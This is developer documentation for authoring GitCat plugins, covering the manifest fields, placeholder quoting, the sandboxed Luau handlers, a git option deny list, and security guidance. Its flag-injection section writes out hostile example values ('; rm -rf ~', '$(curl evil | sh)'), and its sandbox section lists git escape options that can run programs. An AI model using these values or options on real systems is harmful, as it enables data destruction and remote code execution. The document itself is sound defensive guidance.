---
description: Author a GitCat plugin — a declarative plugin.json that contributes ⌘K commands, lifecycle hooks, panels, diff-highlighting languages and Tama skins; commands and hooks run a shell command or a sandboxed Luau handler.
---

# Writing a plugin

A GitCat plugin is one **declarative** `plugin.json` file. It can contribute:

- **[Commands](#commands)** — actions in the ⌘K palette.
- **[Hooks](#hooks)** — actions GitCat runs when something happens (a repo opens, a commit is created, an undo runs, …).
- **[Panels](#panels)** — small surfaces built from a fixed set of widgets GitCat renders itself.
- **[Languages](#languages)** — keyword and comment syntax for diff highlighting.
- **A [Tama skin](#tama-skins)** — alternate art and voice for Tama.

Panels, languages and skins are data and run nothing. Commands and hooks run either:

- **A shell `run` string** — a command line GitCat expands and executes, exactly like an external diff/merge tool. It is **not sandboxed**: it runs with your privileges and can do anything the command line can.
- **A [Luau handler](#scripting-with-luau)** — a function in a script the plugin ships, run in a **sandboxed** VM with no filesystem, process or network access. Its only reach outward is `git()`, limited to an [allowlist](#what-git-allows) that refuses repository-changing subcommands unless the command declares `"mutates": true`.

There is no in-process JavaScript or Rust plugin API. GitCat never calls an AI or a network service on a plugin's behalf; a plugin that wants an AI shells out to *your* tool from its `run` line. Install only plugins you trust — see [Security & trust](#security-trust).

To install and manage plugins, see [Using plugins](/guide/plugins).

## The manifest: `plugin.json`

```json
{
  "id": "lint-and-review",
  "name": "Lint & Review",
  "version": "1.0.0",
  "description": "Lint the working tree and hand a commit to an external review tool.",
  "enabled": true,
  "commands": [
    { "id": "lint", "label": "Lint the working tree", "run": "npm run lint", "context": "repo", "placement": "palette" },
    {
      "id": "review-commit",
      "label": "Review this commit",
      "run": "my-review-tool --sha {sha} --repo {repo}",
      "context": "commit",
      "placement": "both"
    }
  ],
  "hooks": [{ "event": "commit-created", "run": "printf '::gitcat.tama ok Nice commit!'" }]
}
```

### Top-level fields

| Field | Required | Type | Notes |
| --- | --- | --- | --- |
| `id` | ✅ | string | `^[a-z0-9][a-z0-9-]*$` — lowercase letters, digits and `-`, not starting with `-`. The enable/remove key; a second plugin with the same `id` is rejected. |
| `name` | ✅ | string | Non-empty display name (Settings, and the ⌘K hint). |
| `version` | ✅ | string | Any non-empty string. Not parsed or compared. |
| `minGitcatVersion` | — | string | Oldest GitCat that can run the plugin — `"1.3.0"` or `"1.3"` (missing parts read as zero). See [below](#requiring-a-gitcat-version). |
| `description` | — | string | One-liner. |
| `enabled` | — | boolean | Default `true`. |
| `commands` | — | array | [Commands](#commands). Default `[]`. |
| `hooks` | — | array | [Hooks](#hooks). Default `[]`. |
| `panels` | — | array | [Panels](#panels). Default `[]`. |
| `languages` | — | array | [Languages](#languages). Default `[]`. |
| `tama` | — | object | A [Tama skin](#tama-skins). |
| `lua` | — | string | Path, relative to the plugin folder, of the main [Luau script](#scripting-with-luau). Required if any command or hook uses a `handler`. |

The manifest must be a regular file of at most **256 KB**.

**Unknown keys are rejected** anywhere in the manifest — including inside a command, hook, panel or widget — and the error names the key (`commands[1].mutatez`), so a typo can't silently drop a safety setting. If the key belongs to a newer GitCat, declare `minGitcatVersion`: that check runs first, so users see "needs GitCat 1.4 or newer" instead of a list of keys.

### Requiring a GitCat version {#requiring-a-gitcat-version}

If you use anything a newer GitCat introduced — a placeholder, widget type or field — set `minGitcatVersion`, and older hosts **refuse the install**, naming both versions. Otherwise the failure is silent: an unknown placeholder expands to nothing, so `rm {file}` becomes plain `rm` on a host without `{file}`. GitCat 1.2 and earlier ignore the field; every host from 1.3 on honours it.

## Commands

| Field | Required | Notes |
| --- | --- | --- |
| `id` | ✅ | Same charset as a plugin id; unique within the plugin. |
| `label` | ✅ | Non-blank text shown in ⌘K. |
| `run` | ✳️ | Shell command [template](#placeholders). Declare **exactly one** of `run` or `handler`. |
| `handler` | ✳️ | Name of a [Luau handler](#scripting-with-luau). Requires a top-level `lua`. |
| `context` | — | What the command operates on. Default `"none"`. |
| `placement` | — | Where it surfaces. Default `"palette"`. |
| `mutates` | — | `true` if it changes the repository. Default `false`. See [Mutating actions & Undo](#mutating-actions-undo). |

### `context`

| Value | Meaning |
| --- | --- |
| `none` *(default)* | Needs nothing. |
| `repo` | Needs only the open repository. |
| `commit` | Needs a selected commit; fills `{sha}`, and `{files}` with its changed paths. |
| `file` | Needs a selected file; fills `{file}`. With none selected, the command is **not run**. |
| `staged` | Fills `{files}` with the currently staged paths, read when it runs. Needs no selection — use it for pre-commit lint/format. With nothing staged it is **not run** ("Nothing is staged"). `{file}` and `{sha}` are not filled. |

Every command appears in ⌘K whatever its context; the context is checked when it runs, and an unmet one is refused with a message from Tama rather than run with an empty token.

### `placement`

| Value | Meaning |
| --- | --- |
| `palette` *(default)* | ⌘K only. |
| `menu` | The native context menu only. |
| `both` | Both. |

**The native context menu isn't wired yet**, so today commands surface only in ⌘K and a `menu`-only command appears nowhere. Use `palette` or `both`.

Commands appear and disappear in ⌘K live as plugins are installed, enabled or disabled.

## Placeholders

A `run` string is a template; `{…}` tokens are replaced before it runs.

| Token | Expands to | Filled today |
| --- | --- | --- |
| `{repo}` | Repository path — also the working directory. | Always. |
| `{sha}` | Selected commit id. | `commit` context. |
| `{file}` | Selected file, repo-relative — from the working tree when Uncommitted changes is showing, otherwise from the commit. | `file` context. |
| `{files}` | Repo-relative paths, **each quoted as its own argument**, space-joined. For `commit`: paths changed against the first parent (all files for a root commit). For `staged`: the index's paths. **Deleted paths are omitted.** | `commit`, `staged`. |
| `{diff}` | Diff text. | Not yet — expands to nothing. |
| `{branch}` | A branch name. | Not yet. |
| `{ref}` | A full ref / tag / symbolic ref. | Not yet. |

For anything not filled, ask git: the command runs in the repository, so `git branch --show-current` works.

Expander rules:

- **Every value is quoted** as one inert argument — no word-splitting, globbing, variable expansion or command substitution. POSIX single quotes for `sh`; double quotes for `cmd.exe` (see [Windows](#windows-caveat)).
- **Narrow grammar**: a token is `{` + one or more lowercase ASCII letters + `}`. Anything else is copied verbatim, so `${HOME}`, `${1}`, `awk '{print $1}'` and `{}` survive.
- **Unknown or absent tokens expand to nothing.**
- **Single pass** — a value containing `{repo}` text is never re-scanned.

### Linting staged files

`{files}` gives you a file list without shell-specific syntax (`$(git diff --cached --name-only)` is `sh`-only):

```json
{ "id": "lint-staged", "label": "Lint staged files", "context": "staged", "run": "npx eslint -- {files}" }
```

`my file.ts` stays one argument, and the line runs unchanged on Windows.

### Guard against flag injection

Placeholder values come from the repository, which a hostile project controls (a branch named `; rm -rf ~`, a file named `$(curl evil | sh)`). Quoting stops *shell* injection, but a value starting with `-` (`--upload-pack=…`) still reaches your tool as an **option**. Put `--` before untrusted placeholders:

```jsonc
"run": "git checkout -- {branch}"
```

### How it runs

- Working directory: the repository. With **no repository open, the command is refused**.
- Shell: `sh -c` on macOS/Linux, `cmd.exe /S /C` on Windows — pipes and arguments work.
- **120-second timeout** (hooks: 30 s).
- stdout is captured with ANSI escapes stripped; a non-zero exit is reported as a normal outcome, not a hard error.
- The process inherits GitCat's environment.

### Windows {#windows-caveat}

Each placeholder value is double-quoted for `cmd.exe` (`"a b.txt"`); your template's own text reaches `cmd` as written. Because quotes can't neutralize everything there, GitCat **fails closed**: it refuses the command if any substituted value contains `& | < > ^ % ! "`, a carriage return or a newline. `{diff}` is therefore almost always refused on Windows.

The template is `cmd` syntax on Windows and `sh` elsewhere. For one line that works on both, stick to a program, arguments and placeholders: `&&`, `||`, `|`, `>` and "double-quoted" arguments mean the same in both. Single quotes, `$VAR`, `$(...)` and backticks are `sh`-only, and the program must exist on Windows (`grep` doesn't).

## Hooks

Each `hooks[]` entry runs a `run` template or a Luau `handler` — **exactly one** — when an event fires. It may also set `mutates`.

```json
"hooks": [{ "event": "repo-opened", "run": "my-tool sync --repo {repo}" }]
```

| `event` | Fires when… |
| --- | --- |
| `repo-opened` | Any repository is opened. |
| `repo-switched` | A repository is opened while moving from a *different* one. |
| `pre-mutation` | GitCat is about to run a history-changing or destructive operation. |
| `commit-created` | You commit through GitCat's commit UI. |
| `undo` | A global Undo runs. |
| `post-mutation` | **Never fires yet** — accepted so manifests stay forward-compatible. |

- **Observers only.** GitCat doesn't wait for hooks, and a hook can't veto anything — not even a slow `pre-mutation` hook.
- Only enabled plugins' hooks run; one that fails to launch is skipped.
- Hooks receive **only `{repo}`** (and `ctx.repo`).
- **30-second timeout.**
- A hook that runs `git commit` itself does **not** re-fire GitCat's events.

## Tama reactions

A command or hook can set Tama's mood by printing this line anywhere in stdout:

```
::gitcat.tama <reaction> <message>
```

| Reaction | Pose | Meaning |
| --- | --- | --- |
| `info` | hint | something to know |
| `busy` | thinking | working on it |
| `ok` | celebrate | that went well |
| `problem` | confused | that didn't go well |

The message is trimmed and capped at ~160 characters, and the directive line is removed from the output Tama shows. If several valid directives are printed, the **last one wins**; with none, the output is shown as usual.

**A plugin can't fake a safety warning**: these four are the only path from plugin output to a pose, and GitCat's alarm and rewrite/undo faces come only from its own checks. Any other token (`danger`, `warn`, garbage) is ignored and can't displace a valid one.

## Scripting with Luau {#scripting-with-luau}

For real logic — branching on `git` output, looping over files — run a **[Luau](https://luau.org) handler** instead of a shell line.

- **`lua`** (top level) — path to the main script, relative to the plugin folder. It must be a real `.lua` file inside the folder (no `..`, no symlink escape), at most 256 KB.
- **`handler`** (command or hook) — the name of a function the script exports. Declaring both `run` and `handler`, or neither, is rejected at install.

```jsonc
{
  "id": "my-scripted-plugin",
  "name": "My Scripted Plugin",
  "version": "1.0.0",
  "lua": "main.lua",
  "commands": [{ "id": "hello", "label": "Say hello", "handler": "hello", "context": "repo" }]
}
```

The script **returns a table** of handler functions, each called with one `ctx` argument:

```lua
-- main.lua
local M = {}

function M.hello(ctx)
  local head = git({ "rev-parse", "--short", "HEAD" })
  if head.ok then
    local sha = (head.stdout:gsub("%s+$", ""))
    print("HEAD is at " .. sha)          -- captured as the command's output
    tama.react("ok", "Hello — HEAD is " .. sha)
    return "done at " .. sha              -- a returned string is appended too
  end
  tama.react("problem", "could not read HEAD")
end

return M
```

### Host API

A handler sees exactly these:

| Name | What it is |
| --- | --- |
| `ctx` | Read-only table mirroring the [placeholders](#placeholders): `ctx.repo`, `ctx.sha`, `ctx.file`, `ctx.files` (array), `ctx.diff`, `ctx.branch`, `ctx.ref`. Filled exactly like the tokens; absent fields are `nil`, `ctx.files` is `{}` when unfilled. Also passed as the argument. |
| `git(args)` | Runs git in the repo with `args`, an **array of strings**. Returns `{ stdout, stderr, code, ok }` (`ok` on exit 0; `code` is `nil` if signal-killed). No shell, so arguments can't inject anything. Subject to [the policy below](#what-git-allows). |
| `tama.react(kind, msg)` | `kind` is `info`, `busy`, `ok` or `problem` ([as above](#tama-reactions)); anything else is ignored. |
| `print(...)` | Appends to the output (tab-joined `tostring`s). |

The command's output is everything printed, plus `tama.react` lines, plus the returned string if any.

### The sandbox {#the-luau-sandbox}

- **Libraries:** `string`, `math`, `table` and Luau's base library only. No `os`, `io` or network; `require`, `load`, `loadstring`, `loadfile`, `dofile`, `getfenv`, `setfenv`, `newproxy`, `pcall` and `xpcall` are removed (so a script can't catch its own limits). `STRIPPED_GLOBALS` in `plugin_lua.rs` is the source of truth.
- **Limits:** 64 MB of memory and a ~5-second wall-clock budget. Hitting either, a compile/runtime error, or a missing handler fails the command with the error shown.
- **A fresh VM per run** — no state carries over.

### What `git()` allows {#what-git-allows}

git can run other programs (aliases, `--upload-pack`, `rebase --exec`, …) and touch paths outside the repo (`--output`, `diff --no-index`, `-C`), so every call is checked **before** git starts and refused with a Lua error unless it fits this policy. `plugin_git_policy.rs` is the source of truth.

- **Read-only, always allowed:** `log`, `show`, `rev-parse`, `rev-list`, `status`, `diff`, `diff-tree`, `diff-index`, `diff-files`, `range-diff`, `whatchanged`, `ls-files`, `ls-tree`, `cat-file`, `blame`, `shortlog`, `describe`, `name-rev`, `for-each-ref`, `show-ref`, `show-branch`, `merge-base`, `cherry`, `grep`, `count-objects`, `check-ignore`, `check-attr`, `check-ref-format`, `version`, `format-patch --stdout` (`--stdout` first), the listing forms of `branch`/`tag`/`stash`/`notes`, reading `reflog`, and `config` reads (`--get`, `--get-all`, `--get-regexp`, `--list`, `config get`, `config list`).
- **Needs `"mutates": true`:** `add`, `rm`, `mv`, `restore`, `reset`, `checkout`, `switch`, `commit`, `merge`, `cherry-pick`, `revert`, `rebase`, and the creating/deleting forms of `branch`, `tag`, `stash`, `notes`.
- **Always refused:** every alias; network commands (`fetch`, `pull`, `push`, `clone`, `ls-remote`, `remote`, `archive`); config writers (`config` writes, `submodule`, `worktree`, `maintenance`); anything that runs a program (`bisect run`, `submodule foreach`, `filter-branch`, `difftool`, `mergetool`, `help`, and `<subcommand> --help`); and anything that destroys Undo's recovery data (`gc`, `prune`, `update-ref`, `reflog expire`/`delete`, `clean`). Use a shell `run` for those.
- **Global options** (before the subcommand): only `--version`, `--no-pager`/`-P`, `--no-optional-locks`, `--no-replace-objects` and the `--*-pathspecs` switches. `-C`, `-c`, `--git-dir`, `--work-tree`, `--config-env`, `--exec-path`, `--namespace` etc. are refused.
- **Escape options are refused** in every spelling (`--opt value`, `--opt=value`, unique abbreviations like `--upload-p`, bundled short flags like `-ix`): `--output`, `--output-directory`/`format-patch -o`, `--exec`/`rebase -x`, `--ext-diff`, `grep -O`/`--open-files-in-pager`, `--upload-pack`, `--receive-pack`, `--no-index`, `--file`/`-F`, `--template`/`commit -t`, `--pathspec-from-file`, `blame --contents`/`-S`/`--ignore-revs-file`, `--orderfile`/`-O`, `format-patch --signature-file`/`--description-file`/`--no-stdout`, `grep -f`, `ls-files -X`/`--exclude-from`/`--exclude-per-directory`, `--help`, and a `-s`/`--strategy` other than git's built-in merge strategies. A `git diff` path that is absolute, drive-relative (`C:x`) or climbs out with `..` is refused too. Arguments **after `--` are still checked** (a `--` can be an option's value); write such a path as `./--output`.
- **Every call is hardened:** `--no-pager`, `-c core.fsmonitor=false`, hooks off (`core.hooksPath` pointed at a nonexistent directory), `GIT_EDITOR=:` and `GIT_SEQUENCE_EDITOR=:` (no editor ever opens), `GIT_TERMINAL_PROMPT=0`. Removed from the environment: `GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE` and the other repository-location variables, plus `GIT_CONFIG`, `GIT_CONFIG_PARAMETERS`, `GIT_CONFIG_COUNT`/`GIT_CONFIG_KEY_*`/`GIT_CONFIG_VALUE_*`, `GIT_EXTERNAL_DIFF`, `GIT_SSH`, `GIT_SSH_COMMAND` and `GIT_PROXY_COMMAND`. Kept: `GIT_CONFIG_GLOBAL`, `GIT_CONFIG_SYSTEM`, `GIT_CONFIG_NOSYSTEM`, `GIT_EXEC_PATH`.

**Hooks never run from `git()`** — a plugin's commits and checkouts behave as if `--no-verify` were passed, so pre-commit/commit-msg checks (husky, Gerrit's Change-Id) are skipped. This is deliberate: a `mutates` handler can write arbitrary file content into the work tree, and could otherwise overwrite an in-tree hook (`.husky/_`, `.githooks`) and then trigger it.

The rest of your own git config still applies — `filter.*` drivers (Git LFS), commit signing, textconv — and a script can't change it.

::: warning
Within the policy, a `mutates` handler can still write arbitrary content into the work tree — content *you* might later run (a build script, a `package.json` script, a file your config `include`s). Undo restores branches and `HEAD`, not working-tree files. Install a scripted plugin only if you'd run its code yourself.
:::

### Mutating handlers

A handler whose `git()` calls change the repo must set `"mutates": true`. This is enforced: without it, `git()` refuses every repository-changing subcommand, so a handler's writes never run outside [Undo](#mutating-actions-undo).

## Panels {#panels}

A panel is a ⌘K-opened window showing a column of **widgets GitCat renders itself** — no HTML, script or styling. The only thing a widget can do is run one of the plugin's **own** commands, the same way ⌘K does.

```json
{
  "id": "my-panel-plugin",
  "name": "My Panel Plugin",
  "version": "1.0.0",
  "commands": [
    { "id": "status", "label": "Short status", "run": "git status --short", "context": "repo" },
    { "id": "fetch", "label": "Fetch all remotes", "run": "git fetch --all --prune", "context": "repo" }
  ],
  "panels": [
    {
      "id": "overview",
      "title": "Repo overview",
      "items": [
        { "type": "heading", "text": "Working tree" },
        { "type": "text", "text": "Press Re-run to refresh the status below." },
        { "type": "command-output", "command": "status", "label": "git status --short" },
        { "type": "button", "label": "Fetch now", "command": "fetch" }
      ]
    }
  ]
}
```

| Panel field | Required | Notes |
| --- | --- | --- |
| `id` | ✅ | Same charset as a plugin id; unique within the plugin. |
| `title` | ✅ | Non-blank; the ⌘K entry and the window heading. |
| `items` | ✅ | Widgets, top to bottom. May be empty. |

| Widget `type` | Fields | Shows |
| --- | --- | --- |
| `heading` | `text` ✅ | A section heading. |
| `text` | `text` ✅ | A plain-text paragraph. |
| `button` | `label` ✅, `command` ✅ | Runs `command` on click; the result comes back through Tama as if run from ⌘K. |
| `command-output` | `command` ✅, `label` | Shows `command`'s stdout inline. `label` is an optional caption (defaults to the command id). It does **not** run on open — the command might change the repo — so press **Re-run**. A non-zero exit shows its code; a `::gitcat.tama` line still makes Tama react. |

Each panel adds one ⌘K entry, named by its `title` and hinted "Plugin panel · *plugin name*". Panels have no `placement`, and leave ⌘K when the plugin is disabled.

Checked at install: blank `text`/`label`/`title` values, an unknown `type` or key, and a `command` that isn't a command id **in the same plugin** are all rejected. The referenced command's `placement` doesn't matter. It runs with its own `context` (a `file` command still needs a selected file) and, if `mutates`, still takes its snapshot.

[`staged-review`](https://github.com/zangjiucheng/GitCat/tree/main/examples/plugins/staged-review) uses all four widgets.

## Tama skins {#tama-skins}

A top-level `tama` object gives Tama an alternate look and voice. It's pure data: no commands, no process, no repository needed. Bring real character art — recolours of the default read as off. Users pick it in **Settings → Tama → Skin**, which lists Default, the built-in characters, and every enabled plugin with a `tama` field.

```jsonc
{
  "id": "my-character-skin",
  "name": "My Character",
  "version": "1.0.0",
  "tama": {
    "poses": { "hero": "poses/hero.webp", "curious": "poses/curious.webp" },
    "voicePitch": 1.05,
    "copy": { "greeting": "Hi, I'm filling in for Tama today." }
  }
}
```

| Field | Required | Type | Notes |
| --- | --- | --- | --- |
| `poses` | ✅ | object | Pose key → image path relative to the plugin folder. Keys: `hero`, `curious`, `confident`, `thinking`, `happy`, `alarm`, `shocked`, `sleep`; any other key is rejected at install. Override some or all — omitted poses use the default art. Paths may not be absolute or contain `..`. Each image must be a `.webp` or `.png` of at most 512 KB inside the plugin folder; one that isn't is skipped. |
| `voicePitch` | — | number | Multiplier on Tama's sound effects (`> 1` higher). Default `1.0`. Must be finite; clamped to `[0.5, 2.0]`. |
| `copy` | — | object | Lines of text. When the skin is applied, one is shown as a toast — `applied`, else `greeting`, else `hero`, else the first — capped at ~160 characters. It can never trigger a safety pose. |

## Languages {#languages}

The diff viewer knows JS/TS keywords; every other file gets a generic grammar with comments, strings and numbers but **no keywords**. A `languages` entry adds keyword-aware highlighting by file extension — a word list and comment syntax, never code.

```jsonc
{
  "id": "my-languages",
  "name": "My Languages",
  "version": "1.0.0",
  "languages": [
    { "id": "python", "extensions": ["py", "pyw"], "keywords": ["def", "class", "return", "import"], "lineComment": "#" },
    {
      "id": "rust",
      "extensions": ["rs"],
      "keywords": ["fn", "let", "mut", "struct", "impl", "match"],
      "lineComment": "//",
      "blockComment": { "start": "/*", "end": "*/" }
    }
  ]
}
```

| Field | Required | Type | Notes |
| --- | --- | --- | --- |
| `id` | ✅ | string | Same charset as a plugin id; the grammar's id. |
| `extensions` | ✅ | string[] | At least one, without the dot (`"py"`), matched case-insensitively. |
| `keywords` | — | string[] | Default `[]` (still better than the generic fallback). |
| `lineComment` | — | string | e.g. `"#"`. Omit for none. |
| `blockComment` | — | object | `{ "start": "…", "end": "…" }`. Omit for none. |

String, number and punctuation rules are GitCat's own and not configurable. If several enabled plugins claim the same extension or language `id`, the one installed or enabled **most recently** wins.

[`language-pack`](https://github.com/zangjiucheng/GitCat/tree/main/examples/plugins/language-pack) covers Python, Rust, Go, Java, C, C++ and Shell.

## Security & trust {#security-trust}

A `run` string is a **user-authored command that runs on your machine** — the same trust boundary as an external diff/merge tool. Install a plugin only if you'd run its commands yourself. GitCat never evaluates `run` in-process. A Luau handler is narrower — the [sandbox](#the-luau-sandbox) plus [`git()`](#what-git-allows) — but still runs real git in your repo. Panels, languages and skins run nothing.

- <a id="mutating-actions-undo"></a>**Mutating actions & Undo.** A command or hook with `"mutates": true` gets a snapshot of `HEAD` and every local branch first, so global Undo covers it; if the snapshot can't be taken, it is **refused**. One without `mutates` runs **outside** Undo — GitCat can't infer it from a `run` string — so **always set it on anything that changes the repo**. As with every snapshot, uncommitted work a `git reset --hard` throws away isn't recoverable.
- **Flag injection is your responsibility** — put `--` before untrusted placeholders ([above](#guard-against-flag-injection)).
- **The subprocess inherits GitCat's environment** and can read its variables.

## Example plugins {#example-plugins}

[`examples/plugins/`](https://github.com/zangjiucheng/GitCat/tree/main/examples/plugins) has ready-to-copy manifests; they're also mirrored under `official/` in the [community index](/guide/plugins#finding-plugins).

| Plugin | Shows |
| --- | --- |
| `hello-tama` | The smallest shell command; `::gitcat.tama` reactions. |
| `open-in-editor` | Placeholders (`{repo}`, `{sha}`) and the `--` guard. |
| `lua-hello` | The smallest Luau handler and the host API. |
| `commit-subject-lint` | A Luau `commit-created` hook and command sharing one function. |
| `language-pack` | `languages` for seven languages. |
| `staged-review` | All four panel widgets, a voice/copy-only skin, and `staged` commands using `{files}`. |
